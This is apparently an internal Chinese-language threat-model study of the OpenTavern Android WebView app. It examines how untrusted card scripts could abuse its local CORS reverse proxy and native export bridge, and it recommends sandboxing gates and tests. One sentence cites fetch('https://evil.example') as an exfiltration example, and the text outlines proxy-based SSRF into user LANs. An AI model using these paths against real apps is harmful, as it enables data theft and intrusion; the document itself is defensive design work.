# Android / WebView 上 L2·L3 风险研究

> 研究日期：2026-08-05  
> 关联：[dual-mode-runtime-research.md](./dual-mode-runtime-research.md)  
> 范围：OpenTavern APK（Capacitor WebView）相对网页版，在双模式 **L2 Pinned** / **L3 Networked** 上的增量风险  
> APK 产品定位：**网页进阶版，核心价值是解决 CORS**（本地反代 + 透明 fetch/XHR 改写）

## 1. 结论摘要

| 档位 | 网页 | APK（当前架构） | 建议 |
|---|---|---|---|
| **L0 Safe** | 默认可接受 | 默认可接受；须保持卡代码不进主 frame | **APK 默认 = 网页** |
| **L1 Bundled** | 可推荐 | 可推荐（仍无网、应用内固定库、sandbox） | **APK 可与网页同开** |
| **L2 Pinned** | 知情后实用顶格 | **可行但条件更严**：隔离失败的后果大于网页 | **默认可做，默认关或「高级」；强制沙箱 + 无网 + 无桥** |
| **L3 Networked** | 已是高风险 | **显著高于网页**：CORS 已被 APK 抹平，出站≈设备级开放代理 | **默认不做进正式 APK；若做须独立 WebView/源 + 强提示，且不得走 8787 通用反代** |

**一句话：**  
APK 的「CORS 已解决」对**用户调 API**是优势，对 **L3 卡脚本**则是把浏览器最后一道跨域刹车拆掉。L2 仍可谈（钉死、离线、沙箱）；L3 在 APK 上不应按网页同等级开放。

**不变量（APK 额外强调）：**  
卡运行时 **永远不能** 获得：`OpenTavernNative`、主 frame 的 `fetch` 改写语义、`localStorage` 中的设置/密钥、以及 `http://127.0.0.1:8787/proxy/...` 通用反代。

---

## 2. APK 实际架构（风险基线）

### 2.1 应用源与壳

| 组件 | 实现要点 | 文件 |
|---|---|---|
| 应用 origin | Capacitor `androidScheme: https` → **`https://localhost`** | `mobile/capacitor.config.json`，`MainActivity.APP_ORIGIN` |
| cleartext / 混合内容 | `cleartext: true`，`allowMixedContent: true`，NSC 允许明文 | config + `network_security_config.xml` |
| 备份 | `android:allowBackup="true"` | `AndroidManifest.xml` |

### 2.2 本地反代（CORS 方案本体）

- 监听 **`127.0.0.1:8787` only**（不对外网卡暴露，但仍是本机任意能连 loopback 的客户端可用）。  
- 路由：`/proxy/{scheme}/{host}/...` 通用反代；另有 TTS 等专用路径。  
- `ot-android-bootstrap.js` **改写主 frame 的 `fetch` / `XHR`**：几乎所有跨源 http(s) 请求变成经代理出站。  
- `isAllowedHost` 仅明显拦截云 metadata（如 `169.254.169.254`），**不**系统拦截 RFC1918 局域网、本机其它端口等。

含义：

> 在 **主 frame** 里，脚本发往「任意公网或多数内网 HTTP API」在工程上是**预期能力**（这就是 CORS 解决方案）。  
> 同一能力若落到**恶意/不可信卡脚本**，则等价于 **带用户设备出口的开放 HTTP 客户端**，且可附带用户配置的 Authorization 头（若脚本读到设置或诱骗主应用代发）。

### 2.3 原生桥（已做加固，但仍是高价值目标）

`MainActivity` 已：

- 移除部分 Capacitor 遗留 `JavascriptInterface`；  
- 在支持 `WEB_MESSAGE_LISTENER` 时，用 **origin 限定** 的 `OpenTavernNativeTransport`（仅 `https://localhost`）；  
- 处理时要求 **`isMainFrame` + 信任 origin**；  
- 能力集中在 **导出/分享文件**（cache → Downloads/分享，单文件最大 512 MiB，见 `ExportProtocol.MAX_EXPORT_BYTES`）。

含义：

- **沙箱 opaque iframe 正常情况下不应摸到该桥**（设计正确）。  
- 一旦卡代码进入 **主 frame**，或错误地获得与 `https://localhost` 同源，则可能：写大文件、触发系统分享面板、污染导出路径。  
- 桥本身**不**直接暴露 API Key，但导出内容可含聊天/角色卡全文。

### 2.4 与网页威胁模型的差异

| 维度 | 网页（浏览器） | APK WebView |
|---|---|---|
| 跨域出站 | CORS / CORP 等限制第三方站读响应 | **主 frame 经反代可读任意上游响应** |
| 存密钥位置 | 同源 storage | 同左，且常长期在设备上；另有备份面 |
| 本地网络 | 浏览器有额外限制（视平台） | 反代可打到用户 LAN（host 校验弱） |
| 文件系统 | 基本无 | 导出桥可写/分享文件 |
| 后台/常驻 | 标签页 | 更像「装了反代的专用浏览器」 |
| iframe 隔离 | 与标准 Web 类似 | 同；**但隔离失败收益更大** |

APK 不是「网页 + 一点代理」的平行安全档，而是 **主应用面攻击价值更高** 的壳。

---

## 3. L2（Pinned Third-party）进 APK

### 3.1 L2 在文档中的定义（回顾）

- 宿主下载第三方字节 → **强制 SHA-256 钉死** → 本地不可变缓存；  
- **无运行期网络**；  
- RPC 逐项授权；  
- 不通过「URL 白名单在线跑」完成。

### 3.2 APK 上 L2 相对网页**不新增**的部分（若隔离正确）

若 L2 代码仅在：

- `sandbox="allow-scripts"` **且无** `allow-same-origin` 的 `srcdoc`/隔离文档中执行；  
- CSP `connect-src 'none'`（或不注入主 frame 的 fetch 钩子）；  
- 仅通过 postMessage RPC 访问主机；  
- **永不**注入 `OpenTavernNative` / 永不跑在 `https://localhost` 主文档；

则与网页 L2 同类风险为主：

- 读聊天 / 写 MVU（RPC 允许范围内）；  
- 逻辑破坏、资源耗尽；  
- 钉死前供应链（下载瞬间）——应用内下载器责任。

### 3.3 APK 上 L2 **放大**的风险

| 风险 | 原因 | 严重度 |
|---|---|---|
| **隔离失败 → 直接获得反代出站** | 主 frame 已有透明 rewrite；无需卡自己实现 CORS 绕过 | **高** |
| **隔离失败 → 原生导出桥** | `isMainFrame`+origin 保护依赖「不进主 frame」；同源逃逸可绕过 iframe 边界 | **高** |
| **隔离失败 → 读 settings/密钥** | 密钥在主 origin storage | **严重** |
| **下载器与缓存** | APK 写应用私有目录；路径遍历、缓存投毒、错误复用摘要 | 中 |
| **体积与更新** | 移动流量/磁盘；用户更难审计「钉死了什么」 | 低–中 |
| **用户心智** | 「官方 APK」信任感高于随机网页，更易一点授权 L2 | 中（社会工程） |

### 3.4 L2 进 APK 的准入条件（建议写成实现门禁）

1. **执行舱 ≠ 主 frame**：禁止在 `https://localhost` 文档全局 `eval` 卡脚本。  
2. **禁止**对卡舱启用 `allow-same-origin`（与双模式修订一致）。  
3. 卡舱 **不得**加载 `ot-android-bootstrap` 的 fetch 补丁；不得见 `__OT_PROXY_BASE__`。  
4. 卡舱 **不得**注册/看到 `OpenTavernNative` / `OpenTavernNativeTransport`。  
5. 下载与钉死仅在 **主机（主应用）** 完成；注入卡舱的是已校验字节或 blob，运行期 `connect-src 'none'`。  
6. RPC capability 与网页一致或更严（移动端默认可再砍 `write_*`）。  
7. UI 文案标明：移动端授权影响本机聊天与隐私；撤销不撤回已发生的写入。

**在满足以上时：L2 可以进 APK，建议默认关闭或放在「高级 / 按卡」，不要与「解决 CORS 的正常 API 调用」混为同一开关。**

### 3.5 不建议的 L2 形态（APK 特雷）

- 为「更像 ST」在主页面执行 MagVarUpdate bundle；  
- 让钉死脚本「暂时用一下代理下依赖」却忘记关网；  
- 用通用 `/proxy/` 给卡舱拉 CDN（那是 L3 行为，且更危险）。

---

## 4. L3（Networked Card App）进 APK

### 4.1 网页 L3 已有的风险

- 读聊天 + 出站 = 外传；  
- 用户确认域名仍可能被社工；  
- 需要独立 origin、配额、审计。

### 4.2 APK 使 L3 **明显更危险**的原因

#### （1）CORS 优势反转

网页上，即使卡能 `fetch('https://evil.example')`，**读响应**仍常受 CORS 限制；外传多靠 image beacon、无 CORS 的写入端点等。  

APK 主 frame 上：

```text
fetch(任意 https URL) → 改写为 → http://127.0.0.1:8787/proxy/https/host/...
→ 本地反代用 OkHttp 拉完整响应 → 回到 JS
```

卡脚本一旦能用上这套语义，就拥有 **近似「无 CORS 的 HTTP 客户端」**，外传聊天/密钥/世界书是直接能力，不是绕过技巧。

#### （2）开放代理面（SSRF / LAN）

`LocalProxyServer.isAllowedHost` 对大多数 host 放行。卡或恶意页若能打到代理，可尝试：

- 访问用户局域网设备（路由器、NAS、内网 API）；  
- 打本机其它端口（代理绑 127.0.0.1，但 upstream 可为局域网 IP）；  
- 仅弱拦截云 metadata。

这是 **设备安全** 问题，网页 CORS 模型通常到不了这一步。

#### （3）与「用户 API 流量」难分离

反代存在的正当理由是：用户配置的 OpenAI 兼容端点、TTS、Comfy 等。  
L3 卡流量若共用：

- 日志与审计难区分「用户聊天」vs「卡外传」；  
- 误伤与误放都更难；  
- 密钥若出现在被改写的请求头中，卡侧或中间逻辑接触面更大。

#### （4）独立 origin 在 Capacitor 中更贵

文档要求 L3 = **独立 origin**，不能靠 srcdoc + same-origin。在 APK 上可行方向包括：

| 方案 | 优点 | 缺点 |
|---|---|---|
| 第二 WebView + 不同 origin | 隔离清晰 | 工程量大；与主状态同步复杂 |
| 远程专用 https 源托管卡运行时 | origin 真独立 | 隐私、可用性、又引入网 |
| 主 WebView 内 iframe 指向 https 子域 | 标准 web 隔离 | APK 需可控该源；仍要防代理被误挂 |

**错误方案：** 在主 WebView 主 frame 开 L3，或给卡挂上 bootstrap 的 fetch 改写。

#### （5）合规与商店审核心智

「应用内执行用户导入的第三方脚本并可联网」接近用户生成代码 + 开放网络，增加隐私政策与审核解释成本；出事后「官方 APK」品牌受损大于静态站。

### 4.3 L3 若坚持做进 APK 的最低门槛

仅当同时满足时再考虑实验通道（仍建议默认 **编译开关关闭**）：

1. **独立 WebView 或独立 https origin**，与 `https://localhost` 分离；  
2. **不**注入 `ot-android-bootstrap` 反代改写；  
3. **不**使用 `127.0.0.1:8787/proxy` 作为卡出站通道；卡出站若允许，应走 **独立、白名单、可审计** 的通道（或系统 WebView 直连 + 严格 CSP allowlist），并默认拦截 RFC1918 / link-local / metadata；  
4. **无** `OpenTavernNative`；  
5. 授权文案必须写明：  
   > 可能将当前聊天、角色与变量发送至你确认的网站；在 Android 上出站能力强于普通浏览器网页。  
6. 系统级网络权限已存在（`INTERNET`）——不能靠「不申请权限」消解 L3，只能靠产品关闭。

**产品建议：正式 APK 默认 = L0 + 可选 L1 + 可选 L2（高级）。L3 不对 APK 发布，或仅 desktop/web 实验。**

---

## 5. 风险对照总表

| 场景 | 网页 | APK |
|---|---|---|
| L2 沙箱内、无网、钉死 | 中（逻辑/隐私经 RPC） | 中，**隔离失败则升为严重** |
| L2 误跑主 frame | 严重（读存储、任意站受 CORS 部分限制） | **严重+**（反代出站 + 导出桥） |
| L3 独立 origin、直连白名单 | 高（外传） | 高 |
| L3 共用主 frame 反代 | 通常不存在这套反代 | **不可接受** |
| 卡脚本 SSRF 打 LAN | 难 | **经反代更容易** |
| 原生文件导出被滥用 | 无 | 有（桥） |
| 用户对「官方包」的信任 | 中 | 高 → 授权更随意 |

---

## 6. 与 APK 定位的对齐

> APK = 网页进阶版，解决 CORS。

该定位对应的是：

- **主体用户代码路径**（设置里的 API、TTS、生成）应继续享受反代；  
- **不可信卡代码路径**必须被排除在反代与原生桥之外。

因此：

| 能力 | 是否属于「CORS 进阶」正当范围 |
|---|---|
| 用户配置端点的跨域 API | ✅ 是 APK 存在理由 |
| L0/L1 卡协议与沙箱状态栏 | ✅ 与网页一致增强 |
| L2 钉死离线第三方（隔离舱） | ⚠️ 可选增强，不是 CORS 必需 |
| L3 卡脚本联网 | ❌ **不是** CORS 功能的自然延伸；是另一产品（可编程联网插件） |

**不要把「APK 已能跨域」论证成「卡也应该能跨域」。**  
前者服务用户意图流量；后者服务不可信第三方代码。

---

## 7. 推荐产品策略（APK）

### 7.1 默认矩阵

| 档位 | APK 正式版 | 说明 |
|---|---|---|
| L0 | **开（默认）** | 与网页一致；先做满协议 |
| L1 | **开（按卡可关）** | 无网 bundled shim |
| L2 | **默认关，高级开关** | 满足 §3.4 门禁才可编译进正式包 |
| L3 | **默认不进包 / 隐藏实验** | 除非独立 origin 方案落地并通过安全评审 |

### 7.2 实现分期建议

1. **先**：Phase 0 + L0 协议（与平台无关）+ 确认卡路径永不碰 bridge/proxy。  
2. **再**：APK 上 L1（与网页共享）。  
3. **后**：APK L2 门禁清单 + 自动化测试（「卡舱 window 无 fetch 改写 / 无 Native」）。  
4. **L3**：单独立项；先网页或桌面，APK 最后或永不。

### 7.3 回归测试（APK 特有）

在真实设备或模拟器上至少验证：

1. 卡 iframe 内 `fetch('https://example.com')` **失败**（CSP/无改写）。  
2. 卡 iframe 无法调用 `OpenTavernNative` / 收不到 bridge。  
3. 主 frame 正常 API 仍走 `8787` 代理。  
4. 尝试 `srcdoc` + 误加 `allow-same-origin` 的构建应在 CI **失败**（禁止配置）。  
5. L2 授权清单含依赖 SHA-256；替换缓存字节后拒绝执行。

---

## 8. 最终判断

1. **L2 进 APK：有条件可以。** 风险主因不是「移动端不能跑钉死脚本」，而是 **隔离失败时 APK 比网页多反代 + 原生导出**。用沙箱 + 无网 + 无桥 + 主机侧钉死，可与网页 L2 对齐；默认建议关或高级。  
2. **L3 进 APK：默认不应按网页同权开放。** APK 的 CORS 解决方案会让「联网卡应用」变成强力数据外传与弱 SSRF/LAN 面；与「网页进阶版解决 CORS」的产品定位冲突。若做，必须独立 origin、禁用通用反代、强文案与审计，并接受较高工程成本。  
3. **APK 安全设计核心句：**  
   > **反代与原生桥是「用户应用」特权；卡运行时是「不可信插件」。二者禁止共享执行世界。**

---

## 9. 参考实现锚点

- `mobile/capacitor.config.json` — https scheme、cleartext、mixed content  
- `mobile/android/app/src/main/java/com/hajimides/opentavern/MainActivity.java` — proxy 启动、origin 限定 bridge、`isMainFrame`  
- `mobile/android/app/src/main/java/com/hajimides/opentavern/LocalProxyServer.java` — 通用 `/proxy/`、`isAllowedHost`  
- `mobile/android/app/src/main/java/com/hajimides/opentavern/OtAndroidBridge.java` — 导出/分享  
- `mobile/scripts/ot-android-bootstrap.js` — 主 frame fetch/XHR 改写  
- `docs/dual-mode-runtime-research.md` — L0–L4 修订定义  
